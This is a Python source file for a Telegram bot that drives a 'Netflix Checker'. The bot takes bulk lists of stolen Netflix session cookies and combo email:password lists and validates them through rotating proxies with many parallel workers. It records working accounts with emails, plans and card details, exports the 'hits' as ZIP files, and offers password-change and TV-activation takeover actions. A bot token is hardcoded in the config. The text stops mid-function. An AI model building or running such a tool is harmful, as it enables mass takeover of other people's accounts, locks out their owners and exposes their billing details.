"""bot.py — Telegram UI for Netflix Checker v8.2+ (ZIP + SOCKS/HTTP proxy support)."""

import asyncio
import contextlib
import html
import io
import logging
import os
import re
import sqlite3
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path

from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import BadRequest, RetryAfter, TelegramError
from telegram.ext import (
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

from checker import (
    CheckResult,
    ProxyPool,
    auto_parse_cookies,
    build_hits_zip,
    change_password,
    check_proxy,
    check_with_retry,
    extract_all_cookies_from_text,
    format_clean_cookie,
    format_netscape_cookie,
    init_db,
    is_proxy_list_text,
    parse_proxies_from_text,
    parse_proxy,
    save_hit_db,
    split_cookie_blocks,
    split_cookies_from_text,
    split_json_cookies,
    tv_activate,
)

# ===== CONFIG =====
TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "8715756346:AAHXSSsgz2MYp8PhaZY88NUpbwfqgRxvLDA").strip()
ALLOWED_USER_IDS = {
    int(x)
    for x in os.environ.get("ALLOWED_USER_IDS", "").replace(" ", "").split(",")
    if x.strip().isdigit()
}

DATA_DIR = Path(os.environ.get("DATA_DIR", "./data"))
DATA_DIR.mkdir(parents=True, exist_ok=True)
DB_PATH = str(DATA_DIR / "hits.db")

MAX_THREADS = int(os.environ.get("MAX_THREADS", "100"))
DEFAULT_THREADS = int(os.environ.get("DEFAULT_THREADS", "20"))
DEFAULT_RETRIES = int(os.environ.get("DEFAULT_RETRIES", "3"))
MAX_COOKIES_PER_JOB = int(os.environ.get("MAX_COOKIES_PER_JOB", "50000"))
MAX_UPLOAD_MB = 20  # Telegram Bot API getFile limit

logging.basicConfig(
    format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    level=os.environ.get("LOG_LEVEL", "INFO"),
)
log = logging.getLogger("nftg")

# ===== MENU =====
MENU_CHECK = "🍿 Check Cookies"
MENU_PROXIES = "🌐 Proxies"
MENU_SETTINGS = "⚙️ Settings"
MENU_STATUS = "📊 Status"
MENU_HITS = "🏆 Hits"
MENU_EXPORT = "📥 Export"
MENU_TV = "📺 TV Activate"
MENU_PASSWORD = "🔐 Password"
MENU_HELP = "❓ Help"

MENU_BUTTONS = {
    MENU_CHECK, MENU_PROXIES, MENU_SETTINGS, MENU_STATUS,
    MENU_HITS, MENU_EXPORT, MENU_TV, MENU_PASSWORD, MENU_HELP,
}

REPLY_KEYBOARD = ReplyKeyboardMarkup(
    [
        [MENU_CHECK, MENU_PROXIES],
        [MENU_SETTINGS, MENU_STATUS],
        [MENU_HITS, MENU_EXPORT],
        [MENU_TV, MENU_PASSWORD],
        [MENU_HELP],
    ],
    resize_keyboard=True,
    input_field_placeholder="Paste cookies, ZIP/TXT file, or proxy list…",
)


# ===== STATE =====
class State:
    def __init__(self):
        self.flows = {}
        self.jobs = {}
        self.proxy_pool = ProxyPool()
        self.hits = {}
        self.hit_counter = 0
        self.hit_order = []
        self.default_threads = DEFAULT_THREADS
        self.default_retries = DEFAULT_RETRIES

    def add_hit(self, result: CheckResult) -> int:
        self.hit_counter += 1
        hid = self.hit_counter
        self.hits[hid] = result
        self.hit_order.append(hid)
        if len(self.hit_order) > 1500:
            old = self.hit_order[:700]
            self.hit_order = self.hit_order[700:]
            for k in old:
                self.hits.pop(k, None)
        return hid

    def get_hit(self, hid: int):
        return self.hits.get(hid)

    def recent_hits_with_ids(self, n: int = 30):
        out = []
        for hid in reversed(self.hit_order[-n:]):
            if hid in self.hits:
                out.append((hid, self.hits[hid]))
        return out

    def recent_hits(self, n: int = 30):
        return [h for _, h in self.recent_hits_with_ids(n)]


ST = State()


@dataclass
class CheckJob:
    chat_id: int
    cookies: list
    threads: int
    retries: int
    proxy_pool: ProxyPool
    stop: threading.Event = field(default_factory=threading.Event)
    done: bool = False
    total: int = 0
    checked: int = 0
    hits: int = 0
    ultra: int = 0
    premium: int = 0
    standard: int = 0
    basic: int = 0
    other: int = 0
    error: int = 0
    bad: int = 0
    blocked: int = 0
    started: float = 0.0
    message_id: int = None

    def __post_init__(self):
        self.total = len(self.cookies)


# ===== AUTH =====
def restricted(func):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        u = update.effective_user
        c = update.effective_chat
        m = update.effective_message
        if not u or not c:
            return
        if c.type != "private":
            if m:
                await m.reply_text("💬 This bot works in private chat only.")
            return
        if ALLOWED_USER_IDS and u.id not in ALLOWED_USER_IDS:
            if m:
                await m.reply_text(
                    f"🚫 <b>Access denied.</b>\n\nYour ID: <code>{u.id}</code>",
                    parse_mode=ParseMode.HTML,
                )
            return
        return await func(update, ctx)

    wrapper.__name__ = func.__name__
    return wrapper


# ===== FORMATTING =====
def esc(v) -> str:
    return html.escape(str(v), quote=False)


def fmt_eta(s: float) -> str:
    s = max(0, int(s))
    if s < 60:
        return f"{s}s"
    if s < 3600:
        return f"{s // 60}m {s % 60:02d}s"
    return f"{s // 3600}h {(s % 3600) // 60}m"


def bar(pct: float, width: int = 14) -> str:
    filled = max(0, min(width, int(round(width * pct / 100))))
    return "█" * filled + "░" * (width - filled)


def progress_text(job: CheckJob) -> str:
    elapsed = max(time.monotonic() - job.started, 0.001)
    rate = job.checked / elapsed
    remaining = (job.total - job.checked) / rate if rate > 0 else 0
    pct = (job.checked / job.total * 100) if job.total else 0

    lines = [
        "⏳ <b>Checking cookies…</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"<code>{bar(pct)}</code>  <b>{pct:.0f}%</b>",
        "",
        f"📊 <b>{job.checked}</b> / {job.total}",
        f"💎 Hits: <b>{job.hits}</b>  "
        f"<i>(👑{job.ultra} ⭐{job.premium} ✳️{job.standard} ✴️{job.basic} 🔸{job.other})</i>",
        f"❌ Bad: {job.bad}  ·  ⚠️ Err: {job.error}  ·  🚫 Blocked: {job.blocked}",
        f"👥 {job.threads}w  ·  ⚡ {rate:.1f}/s  ·  ⏱ ETA {fmt_eta(remaining)}",
    ]
    if job.proxy_pool.has:
        alive = job.proxy_pool.alive_count
        total_p = job.proxy_pool.initial_total or len(job.proxy_pool.get_all_proxies())
        lines.append(
            f"🌐 Proxies: <b>{alive}</b>/{total_p} alive  ·  "
            f"{job.proxy_pool.killed_count} killed"
        )
    else:
        lines.append("🌐 Proxies: <b>direct</b>")
    return "\n".join(lines)


def hit_keyboard(hid: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("📋 NetflixId", callback_data=f"h:nfid:{hid}"),
            InlineKeyboardButton("🍪 Cookie", callback_data=f"h:cookie:{hid}"),
        ],
        [
            InlineKeyboardButton("🔗 Open", callback_data=f"h:open:{hid}"),
            InlineKeyboardButton("📺 TV", callback_data=f"h:tv:{hid}"),
            InlineKeyboardButton("🔐 PW", callback_data=f"h:pw:{hid}"),
        ],
    ])


def format_hit(r: CheckResult) -> str:
    icon = {"HIT": "🟢", "ON_HOLD": "🟡", "FREE": "🔵"}.get(r.status, "⚪️")
    tier_badge = {
        "ULTRA_PREMIUM": "👑 ULTRA PREMIUM",
        "PREMIUM": "⭐ PREMIUM",
        "STANDARD": "✳️ STANDARD",
        "BASIC": "✴️ BASIC",
    }.get(r.tier, f"🔸 {r.tier}")

    cd = (
        f"{r.country_code} · {r.country_name}"
        if r.country_name and r.country_name != r.country_code
        else r.country_code
    )

    lines = [
        f"{icon} <b>{esc(r.status)}</b>",
        f"{tier_badge}",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"📧 <code>{esc(r.email)}</code>",
        f"🌍 {esc(cd)}",
    ]
    if r.plan and r.plan not in ("UNKNOWN", "N/A"):
        lines.append(f"🎬 <b>{esc(r.plan)}</b>")
    if r.price not in ("Unknown", "N/A", ""):
        nxt = (
            f"  ·  next {esc(r.next_billing)}"
            if r.next_billing not in ("Unknown", "N/A", "")
            else ""
        )
        lines.append(f"💳 <b>{esc(r.price)}</b>{nxt}")
    if r.video_quality not in ("N/A", ""):
        lines.append(f"📺 {esc(r.video_quality)} × {esc(r.screens)} screens")
    if r.profiles:
        lines.append(f"👥 {r.profiles} profiles")
        pn = getattr(r, "profile_name", "N/A")
        if pn and pn != "N/A":
            lines.append(f"    <i>{esc(pn)}</i>")
        elif r.profile_names and r.profile_names != "N/A":
            names = r.profile_names
            if len(names) > 70:
                names = names[:70] + "…"
            lines.append(f"    <i>{esc(names)}</i>")
    if getattr(r, "verified", "") in ("true", "false"):
        lines.append(f"✉️ Verified: <b>{esc(r.verified)}</b>")
    if r.extra_members:
        lines.append(f"➕ {r.extra_members} extra member(s)")
    if r.card_display not in ("N/A", ""):
        lines.append(f"🏦 {esc(r.card_display)}")
    if r.member_since not in ("Unknown", "N/A", ""):
        lines.append(f"🗓 Member since {esc(r.member_since)}")
    if r.login_url and r.login_url != "N/A":
        lines.append(f'🔗 <a href="{html.escape(r.login_url)}">Open Account</a>')
    if r.cookie:
        c = r.cookie[:850]
        lines.append(f"🍪 <code>{esc(c)}{'…' if len(r.cookie) > 850 else ''}</code>")
    return "\n".join(lines)


# ===== FILE / TEXT EXTRACTION =====
async def extract_raw_texts(msg) -> list:
    """Return list of decoded texts from message (text/caption or doc/zip)."""
    if not msg:
        return []
    texts = []

    if msg.document:
        doc = msg.document
        name = (doc.file_name or "").lower()
        mime = doc.mime_type or ""
        allowed = (
            name.endswith((".txt", ".json", ".csv", ".zip", ".log", ".har"))
            or mime.startswith("text/")
            or "json" in mime
        )
        if not allowed:
            return []
        if doc.file_size and doc.file_size > MAX_UPLOAD_MB * 1024 * 1024:
            return []

        try:
            data = await (await doc.get_file()).download_as_bytearray()
        except Exception:
            return []
        b = bytes(data)

        if name.endswith(".zip"):
            try:
                with zipfile.ZipFile(io.BytesIO(b), "r") as z:
                    for info in z.infolist():
                        if info.is_dir():
                            continue
                        fn = info.filename.lower()
                        base = os.path.basename(fn)
                        if fn.endswith((".txt", ".json", ".csv", ".log", ".har")) or "." not in base:
                            try:
                                raw = z.read(info.filename)
                                if raw:
                                    texts.append(raw.decode("utf-8-sig", "ignore"))
                            except Exception:
                                pass
            except Exception as exc:
                log.warning("zip parse failed: %s", exc)
        else:
            texts.append(b.decode("utf-8-sig", "ignore"))
        return texts

    if msg.text:
        texts.append(msg.text)
    if msg.caption and msg.caption != (msg.text or ""):
        texts.append(msg.caption)
    return texts


def dedupe(items):
    seen, out = set(), []
    for x in items:
        x = (x or "").strip()
        if x and x not in seen:
            seen.add(x)
            out.append(x)
    return out


async def extract_cookies_from_msg(msg) -> list:
    texts = await extract_raw_texts(msg)
    cookies = []
    for t in texts:
        cookies.extend(extract_all_cookies_from_text(t))
    return dedupe(cookies)


# ===== PROXY LOADING =====
async def _test_proxies_parallel(proxies):
    with ThreadPoolExecutor(max_workers=min(60, max(4, len(proxies)))) as ex:
        results = list(ex.map(check_proxy, proxies))
    return [(p, lat) for p, (ok, _, lat) in zip(proxies, results) if ok]


async def load_proxies_from_text(msg, text: str):
    proxies = parse_proxies_from_text(text)
    if not proxies:
        await msg.reply_text("❌ No valid proxies found.")
        return
    await msg.reply_text(f"⏳ Testing <b>{len(proxies)}</b> proxies…", parse_mode=ParseMode.HTML)
    working = await asyncio.to_thread(_test_proxies_parallel, proxies)
    ST.proxy_pool.set_working(working)
    await msg.reply_text(
        f"✅ <b>{len(working)}</b>/{len(proxies)} proxies alive & loaded.\n"
        f"🚫 Dead: <b>{len(proxies) - len(working)}</b>\n"
        f"🔄 Active job will use updated pool immediately.",
        parse_mode=ParseMode.HTML,
    )


# ===== JOB RUNNER =====
async def _hit_sender(bot, chat_id: int, queue: asyncio.Queue):
    while True:
        item = await queue.get()
        if item is None:
            break
        result, hid = item
        try:
            await bot.send_message(
                chat_id, format_hit(result),
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
                reply_markup=hit_keyboard(hid),
            )
        except RetryAfter as e:
            await asyncio.sleep(float(e.retry_after) + 1)
            with contextlib.suppress(TelegramError):
                await bot.send_message(
                    chat_id, format_hit(result),
                    parse_mode=ParseMode.HTML,
                    reply_markup=hit_keyboard(hid),
                )
        except TelegramError as e:
            log.warning("send failed: %s", e)
        await asyncio.sleep(0.7)


async def _progress_reporter(bot, chat_id: int, job: CheckJob):
    while not job.done:
        await asyncio.sleep(2.5)
        if not job.message_id:
            continue
        try:
            await bot.edit_message_text(
                progress_text(job),
                chat_id=chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        except RetryAfter:
            pass
        except (BadRequest, TelegramError):
            pass


async def _run_job(bot, job: CheckJob):
    job.started = time.monotonic()
    queue = asyncio.Queue()
    sender = asyncio.create_task(_hit_sender(bot, job.chat_id, queue))
    reporter = asyncio.create_task(_progress_reporter(bot, job.chat_id, job))

    ck_queue = asyncio.Queue()
    for c in job.cookies:
        ck_queue.put_nowait(c)

    async def worker():
        while True:
            try:
                cookie = ck_queue.get_nowait()
            except asyncio.QueueEmpty:
                return
            if job.stop.is_set():
                return
            try:
                result = await asyncio.to_thread(
                    check_with_retry, cookie, job.proxy_pool,
                    job.retries, job.stop,
                )
            except Exception as e:
                result = CheckResult(
                    status="ERROR", msg=str(e),
                    cookie=format_clean_cookie(cookie),
                )
            job.checked += 1
            st = result.status
            if st in ("HIT", "ON_HOLD", "FREE"):
                job.hits += 1
                if result.tier == "ULTRA_PREMIUM":
                    job.ultra += 1
                elif result.tier == "PREMIUM":
                    job.premium += 1
                elif result.tier == "STANDARD":
                    job.standard += 1
                elif result.tier == "BASIC":
                    job.basic += 1
                else:
                    job.other += 1
                hid = ST.add_hit(result)
                save_hit_db(result, DB_PATH)
                queue.put_nowait((result, hid))
            elif st == "BLOCKED":
                job.blocked += 1
            elif st == "ERROR":
                job.error += 1
            else:
                job.bad += 1

    workers = [asyncio.create_task(worker()) for _ in range(job.threads)]
    try:
        await asyncio.gather(*workers, return_exceptions=True)
    finally:
        queue.put_nowait(None)
        job.done = True
        await asyncio.gather(sender, return_exceptions=True)
        reporter.cancel()
        with contextlib.suppress(Exception):
            await reporter

    elapsed = time.monotonic() - job.started
    stopped = "\n🛑 <i>Stopped early</i>" if job.stop.is_set() else ""
    proxy_line = "direct"
    if job.proxy_pool.has:
        total_p = job.proxy_pool.initial_total or len(job.proxy_pool.get_all_proxies())
        proxy_line = f"{job.proxy_pool.alive_count}/{total_p} alive ({job.proxy_pool.killed_count} killed)"
    summary = (
        f"🏁 <b>Check Complete</b>{stopped}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ Elapsed: <b>{fmt_eta(elapsed)}</b>\n"
        f"📊 Checked: <b>{job.checked}</b>/{job.total}\n"
        f"🌐 Proxies: <b>{esc(proxy_line)}</b>\n\n"
        f"💎 Hits: <b>{job.hits}</b>\n"
        f"  👑 Ultra Premium: {job.ultra}\n"
        f"  ⭐ Premium: {job.premium}\n"
        f"  ✳️ Standard: {job.standard}\n"
        f"  ✴️ Basic: {job.basic}\n"
        f"  🔸 Other: {job.other}\n\n"
        f"❌ Bad: {job.bad}  ·  ⚠️ Err: {job.error}  ·  🚫 Blocked: {job.blocked}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "Use /export to download, /tv for TV, /password for password."
    )
    try:
        if job.message_id:
            await bot.edit_message_text(
                summary, chat_id=job.chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        else:
            await bot.send_message(job.chat_id, summary, parse_mode=ParseMode.HTML)
    except TelegramError as e:
        log.warning("summary failed: %s", e)


async def launch_job(update, ctx, cookies):
    chat_id = update.effective_chat.id
    msg = update.effective_message
    existing = ST.jobs.get(chat_id)
    if existing and not existing.done:
        await msg.reply_text(
            "⚠️ A job is already running here.\n"
            "Use /stop to cancel it first, or /status to view progress."
        )
        return
    cookies = dedupe(cookies)[:MAX_COOKIES_PER_JOB]
    if not cookies:
        await msg.reply_text("❌ No usable cookies found.")
        return

    job = CheckJob(
        chat_id=chat_id,
        cookies=cookies,
        threads=min(ST.default_threads, MAX_THREADS),
        retries=ST.default_retries,
        proxy_pool=ST.proxy_pool,
    )
    ST.jobs[chat_id] = job

    proxy_txt = (
        f"{ST.proxy_pool.alive_count}/{ST.proxy_pool.initial_total or len(ST.proxy_pool.get_all_proxies())} alive"
        if ST.proxy_pool.has else "direct"
    )
    status = await msg.reply_text(
        "🚀 <b>Job started</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🍪 Cookies: <b>{job.total}</b>\n"
        f"👥 Workers: <b>{job.threads}</b>\n"
        f"🔄 Retries: <b>{job.retries}</b>\n"
        f"🌐 Proxies: <b>{esc(proxy_txt)}</b>",
        parse_mode=ParseMode.HTML,
    )
    job.message_id = status.message_id
    asyncio.create_task(_run_job(ctx.bot, job))


# ===== COMMANDS =====
def main_menu_text() -> str:
    return (
        "🍿 <b>Netflix Checker v8.2</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📁 <b>Send .txt / .zip file</b> with cookies\n"
        "📋 <b>Paste cookies</b> directly\n"
        "💬 Or reply to a message with /check\n\n"
        "<b>Supported formats</b>\n"
        "• Single cookie\n"
        "• One-per-line .txt\n"
        "• Email/Plan/Cookie export blocks\n"
        "• Netscape multiline cookies\n"
        "• Combo email:pass|cookie\n"
        "• JSON array (multi-account)\n"
        "• ZIP of .txt / .json (recursive)\n"
        "• Proxy lists: socks4/socks5/http\n\n"
        f"⚙️ Workers: <b>{ST.default_threads}</b>  ·  "
        f"Retries: <b>{ST.default_retries}</b>  ·  "
        f"Proxies: <b>{ST.proxy_pool.alive_count if ST.proxy_pool.has else 'direct'}</b>\n\n"
        "👇 <i>Use the menu below</i>"
    )


async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.effective_message.reply_text(
        main_menu_text(),
        parse_mode=ParseMode.HTML,
        reply_markup=REPLY_KEYBOARD,
        disable_web_page_preview=True,
    )


async def cmd_help(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await cmd_start(update, ctx)


async def cmd_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    mode = "🔓 Open to all users" if not ALLOWED_USER_IDS else "🔒 Restricted"
    await update.effective_message.reply_text(
        f"👤 <b>Your Info</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"User ID: <code>{u.id}</code>\n"
        f"Chat ID: <code>{update.effective_chat.id}</code>\n"
        f"Name: {esc(u.first_name)} {esc(u.last_name or '')}\n"
        f"Username: @{esc(u.username) if u.username else '—'}\n\n"
        f"Bot mode: <b>{mode}</b>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    cookies = []
    if msg.reply_to_message:
        cookies = await extract_cookies_from_msg(msg.reply_to_message)
    if not cookies and ctx.args:
        raw = " ".join(ctx.args)
        cookies = extract_all_cookies_from_text(raw)
    if not cookies:
        await msg.reply_text(
            "💡 <b>How to start a check</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "• Send a <code>.txt</code> or <code>.zip</code> file\n"
            "• Paste a cookie into the chat\n"
            "• Reply to a cookie/ZIP with <code>/check</code>\n"
            "• Or <code>/check &lt;cookie&gt;</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    await launch_job(update, ctx, cookies)


@restricted
async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    job = ST.jobs.get(update.effective_chat.id)
    if not job:
        await update.effective_message.reply_text("📊 No job running in this chat.")
        return
    await update.effective_message.reply_text(
        progress_text(job),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    job = ST.jobs.get(update.effective_chat.id)
    if not job or job.done:
        await update.effective_message.reply_text("Nothing running.")
        return
    job.stop.set()
    await update.effective_message.reply_text(
        "🛑 <b>Stopping…</b>\n<i>In-flight checks will finish first.</i>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid in ST.flows:
        ST.flows.pop(uid, None)
        await update.effective_message.reply_text("✅ Flow cancelled.")
    else:
        await update.effective_message.reply_text("Nothing to cancel.")


@restricted
async def cmd_threads(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"👥 <b>Workers</b>: {ST.default_threads} / max {MAX_THREADS}\n"
            f"Usage: <code>/threads 30</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    ST.default_threads = max(1, min(int(ctx.args[0]), MAX_THREADS))
    await update.effective_message.reply_text(
        f"✅ Workers set to <b>{ST.default_threads}</b>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_retries(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"🔄 <b>Retries</b>: {ST.default_retries}\n"
            f"Usage: <code>/retries 5</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    ST.default_retries = max(1, min(int(ctx.args[0]), 10))
    await update.effective_message.reply_text(
        f"✅ Retries set to <b>{ST.default_retries}</b>",
        parse_mode=ParseMode.HTML,
    )


# ===== PROXIES =====
def proxies_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📁 Upload Proxy File", callback_data="px:upload")],
        [
            InlineKeyboardButton("⚡ Test Proxies", callback_data="px:test"),
            InlineKeyboardButton("🧹 Clear", callback_data="px:clear"),
        ],
        [InlineKeyboardButton("📋 List Alive", callback_data="px:list")],
    ])


@restricted
async def cmd_proxies(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    args = ctx.args or []

    if args:
        sub = args[0].lower()
        if sub == "clear":
            ST.proxy_pool.clear()
            await msg.reply_text("🧹 Proxies cleared.")
            return
        if sub == "test":
            all_p = ST.proxy_pool.get_all_proxies()
            if not all_p:
                await msg.reply_text("No proxies loaded to test.")
                return
            await msg.reply_text(f"⏳ Testing {len(all_p)} proxies…")
            working = await asyncio.to_thread(_test_proxies_parallel, all_p)
            ST.proxy_pool.set_working(working)
            await msg.reply_text(
                f"✅ <b>{len(working)}</b>/{len(all_p)} alive.",
                parse_mode=ParseMode.HTML,
            )
            return
        if sub == "add":
            raw = " ".join(args[1:]) if len(args) > 1 else ""
            if not raw and msg.reply_to_message:
                texts = await extract_raw_texts(msg.reply_to_message)
                raw = "\n".join(texts)
            await load_proxies_from_text(msg, raw)
            return
        # fallback treat as list
        await load_proxies_from_text(msg, " ".join(args))
        return

    await menu_proxies(update, ctx)


async def menu_proxies(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    pool = ST.proxy_pool
    all_p = pool.get_all_proxies()
    alive = pool.get_alive_proxies()
    lines = ["🌐 <b>Proxies</b>", "━━━━━━━━━━━━━━━━━━━━━━━━━━━", ""]
    if all_p:
        lines.append(f"📊 <b>{len(alive)}</b> alive / {len(all_p)} loaded")
        lines.append(f"🚫 {pool.killed_count} killed")
        lines.append("")
        if alive:
            lines.append("<b>Alive (first 10)</b>")
            for p in alive[:10]:
                lines.append(f"• <code>{esc(p)}</code>")
            if len(alive) > 10:
                lines.append(f"<i>… {len(alive) - 10} more</i>")
        else:
            lines.append("⚠️ All proxies in cooldown/dead.")
    else:
        lines.append("⚠️ <b>No proxies configured</b>")
        lines.append("Checks will go direct.")
    lines.extend([
        "",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        "Send a <code>.txt</code> proxy file directly or use buttons below:",
        "Supports: <code>socks5://</code>, <code>socks4://</code>, <code>http://</code>, <code>ip:port</code>",
    ])
    await update.effective_message.reply_text(
        "\n".join(lines),
        parse_mode=ParseMode.HTML,
        reply_markup=proxies_keyboard(),
    )


async def on_proxy_action(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    action = q.data.split(":")[1]

    if action == "upload":
        ST.flows[uid] = {"type": "proxy_upload", "step": "await_file"}
        await q.answer()
        await q.message.reply_text(
            "📁 <b>Send proxy file or paste proxy list now.</b>\n"
            "Supports:\n"
            "<code>socks5://host:port</code>\n"
            "<code>socks4://host:port</code>\n"
            "<code>http://host:port</code>\n"
            "<code>host:port:user:pass</code>\n\n"
            "Send /cancel to abort.",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "test":
        all_p = ST.proxy_pool.get_all_proxies()
        if not all_p:
            await q.answer("No proxies loaded", show_alert=True)
            return
        await q.answer("Testing…")
        await q.message.reply_text(f"⏳ Testing {len(all_p)} proxies…")
        working = await asyncio.to_thread(_test_proxies_parallel, all_p)
        ST.proxy_pool.set_working(working)
        await q.message.reply_text(
            f"✅ <b>{len(working)}</b>/{len(all_p)} alive.",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "clear":
        ST.proxy_pool.clear()
        await q.answer("Cleared")
        await q.message.reply_text("🧹 Proxies cleared.")
        return

    if action == "list":
        alive = ST.proxy_pool.get_alive_proxies()
        if not alive:
            await q.answer("No alive proxies", show_alert=True)
            return
        await q.answer()
        await q.message.reply_text(
            "\n".join(f"• <code>{esc(p)}</code>" for p in alive[:50]),
            parse_mode=ParseMode.HTML,
        )


# ===== HITS / EXPORT =====
@restricted
async def cmd_hits(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, timestamp "
            "FROM hits ORDER BY timestamp DESC LIMIT 25"
        ).fetchall()
        total = conn.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text(
            "🏆 <b>No hits stored yet.</b>",
            parse_mode=ParseMode.HTML,
        )
        return
    lines = [
        f"🏆 <b>Hits</b>  <i>({total} total)</i>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        "",
    ]
    for email, tier, cc, plan, price, ts in rows:
        icon = {
            "ULTRA_PREMIUM": "👑", "PREMIUM": "⭐",
            "STANDARD": "✳️", "BASIC": "✴️",
        }.get(tier, "🔸")
        lines.append(f"{icon} <code>{esc(email)}</code>")
        lines.append(f"    {esc(plan)} · {esc(cc)}")
    lines.append("")
    lines.append("📥 Use <code>/export</code> to download all as ZIP.")
    await update.effective_message.reply_text(
        "\n".join(lines),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_export(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    try:
        conn = sqlite3.connect(DB_PATH)
        conn.row_factory = sqlite3.Row
        rows = conn.execute("SELECT * FROM hits ORDER BY timestamp DESC").fetchall()
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text("📭 No hits to export.")
        return

    results = []
    for row in rows:
        d = dict(row)
        results.append(CheckResult(
            status=d.get("status") or "HIT",
            email=d.get("email") or "Hidden",
            tier=d.get("tier") or "OTHER",
            country_code=d.get("country") or "XX",
            country_name=d.get("country_name") or d.get("country") or "Unknown",
            plan=d.get("plan") or "UNKNOWN",
            price=d.get("price") or "Unknown",
            next_billing=d.get("next_billing") or "Unknown",
            card_display=d.get("card_display") or "N/A",
            profiles=d.get("profiles") or 0,
            profile_names=d.get("profile_names") or "N/A",
            profile_name=d.get("profile_name") or "N/A",
            member_since=d.get("member_since") or "Unknown",
            video_quality=d.get("video_quality") or "N/A",
            screens=d.get("screens") or "N/A",
            member_status=d.get("member_status") or "CURRENT_MEMBER",
            login_url=d.get("login_url") or "https://www.netflix.com/login",
            nftoken=d.get("nftoken") or "N/A",
            cookie=d.get("cookie") or "",
            extra_members=d.get("extra_members") or 0,
            verified=d.get("verified") or "false",
        ))

    buf = build_hits_zip(results)
    await update.effective_message.reply_document(
        document=buf,
        filename=f"netflix_hits_{datetime.now():%Y%m%d_%H%M%S}.zip",
        caption=(
            f"📦 <b>{len(results)}</b> hits grouped by tier/country\n"
            f"🕒 {datetime.now():%Y-%m-%d %H:%M}"
        ),
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_clearhits(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("DELETE FROM hits")
    conn.commit()
    conn.close()
    ST.hits.clear()
    ST.hit_order.clear()
    await update.effective_message.reply_text(
        "🧹 <b>All hits cleared.</b>", parse_mode=ParseMode.HTML
    )


# ===== HIT CARD ACTIONS =====
async def on_hit_action(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    parts = q.data.split(":")
    if len(parts) != 3:
        await q.answer("Invalid")
        return
    _, action, hid_str = parts
    try:
        hid = int(hid_str)
    except ValueError:
        await q.answer("Invalid")
        return
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired (too old)", show_alert=True)
        return

    uid = q.from_user.id

    if action == "nfid":
        await q.answer("Sending NetflixId…")
        parsed = auto_parse_cookies(hit.cookie)
        nfid = parsed.get("NetflixId", hit.cookie)
        await q.message.reply_text(
            f"🔑 <b>NetflixId</b>\n<code>{esc(nfid)}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "cookie":
